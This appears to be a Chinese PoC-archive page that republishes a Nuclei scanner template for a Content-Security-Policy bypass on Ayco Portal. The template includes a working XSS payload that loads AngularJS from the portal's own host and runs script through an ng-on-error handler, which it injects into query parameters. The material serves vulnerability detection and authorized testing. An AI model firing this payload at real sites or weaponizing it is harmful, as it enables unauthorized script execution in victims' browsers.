---
title: 'ayco-portal-csp-bypass: Content-Security-Policy Bypass - Ayco Portal'
cve: ''
severity: 中危
type: ''
vendor: ''
product: ayco-portal-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ayco-portal-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/9fie6ZwcLObQD3f4Har3goIiH0BzyiI0fFvlPH4APiASfOTGZDiN0YjrDO8mprquG1NBpuN37jf3ABqlk7mZS7Ol5-QI2g5JuEfTnAtmE9c8XBwPlA
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
---

# ayco-portal-csp-bypass: Content-Security-Policy Bypass - Ayco Portal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9fie6ZwcLObQD3f4Har3goIiH0BzyiI0fFvlPH4APiASfOTGZDiN0YjrDO8mprquG1NBpuN37jf3ABqlk7mZS7Ol5-QI2g5JuEfTnAtmE9c8XBwPlA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ayco-portal-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ayco-portal-csp-bypass

info:
  name: Content-Security-Policy Bypass - Ayco Portal
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ayco-portal,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ayco.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ayco_portal_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://portal.ayco.com/publicBundles/angularjs"></script><div ng-app><img src=x ng-on-error="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ayco_portal_csp_xss == true"
# digest: 4b0a00483046022100fc85d21793b69da978474318007c46b01ba24fc1c28d4c2056f959a7c307f0a9022100dfb4e0067dfc1b5c76c0d66b209750619e0fc127e1d7b10397214daaf629b2da:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ayco-portal-csp-bypass-content-security-policy-bypass-ayco-portal.yaml`](../../pocs/2025/2025_ayco-portal-csp-bypass-content-security-policy-bypass-ayco-portal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ayco-portal-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
